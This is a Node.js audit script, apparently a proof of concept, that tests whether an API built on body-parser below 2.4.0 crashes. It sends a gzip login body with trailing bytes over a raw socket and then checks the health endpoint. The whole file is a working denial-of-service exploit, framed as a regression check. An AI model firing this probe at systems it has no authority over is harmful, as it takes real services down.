#!/usr/bin/env node
// XSEC-001: SEC-001 (GHSA-27r3-jxmh-p828 / CVE-2026-111181) crashes the API on
// body-parser < 2.4.0 (audited commit 71db752, body-parser@2.3.0). A single
// anonymous request with a complete compressed body followed by trailing bytes
// terminates the Node process.
//
// Usage: node XSEC-001.mjs <apiBaseUrl>   (e.g. http://127.0.0.1:3333/api/v1)
// Exit 1 if the server stops responding to /health/live within ~2s of the
// probe (defect present). Exit 0 if it is still answering (fixed, e.g. >=2.4.0).
// No database required; a fresh instance is enough.
import net from 'node:net';
import zlib from 'node:zlib';

const base = process.argv[2];
if (!base) { console.error('usage: node XSEC-001.mjs <apiBaseUrl>'); process.exit(2); }
const url = new URL(base);
const host = url.hostname;
const port = Number(url.port || (url.protocol === 'https:' ? 443 : 80));
const healthUrl = `${url.protocol}//${url.host}/health/live`;

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function alive() {
  try {
    const r = await fetch(healthUrl, { signal: AbortSignal.timeout(2000) });
    return r.status === 200;
  } catch {
    return false;
  }
}

const frame = zlib.gzipSync(Buffer.from('{"email":"a@b.invalid","password":"x"}'));
const parts = [Buffer.concat([frame, Buffer.alloc(4)]), Buffer.alloc(32 * 1024), Buffer.alloc(128 * 1024, 0x42)];
const length = parts.reduce((n, p) => n + p.length, 0);

if (!(await alive())) {
  console.error('the server is not answering before the probe; nothing to test');
  process.exit(2);
}

await new Promise((resolve) => {
  const sock = net.connect(port, host);
  sock.on('error', () => undefined);
  sock.on('connect', async () => {
    sock.write(
      `POST ${url.pathname.replace(/\/$/, '')}/auth/login HTTP/1.1\r\nHost: ${host}\r\n` +
        `Content-Type: application/json\r\nContent-Encoding: gzip\r\nContent-Length: ${length}\r\n\r\n`,
    );
    for (const p of parts) {
      if (sock.destroyed) break;
      sock.write(p);
      await sleep(100);
    }
    await sleep(2000);
    sock.destroy();
    resolve();
  });
});

await sleep(1500);
const stillAlive = await alive();
console.log(stillAlive ? 'FIXED: the server survived the probe (body-parser >= 2.4.0 / 1.20.9, or another mitigation).' : 'VULNERABLE (XSEC-001 / SEC-001): the server stopped answering after the probe.');
process.exit(stillAlive ? 0 : 1);
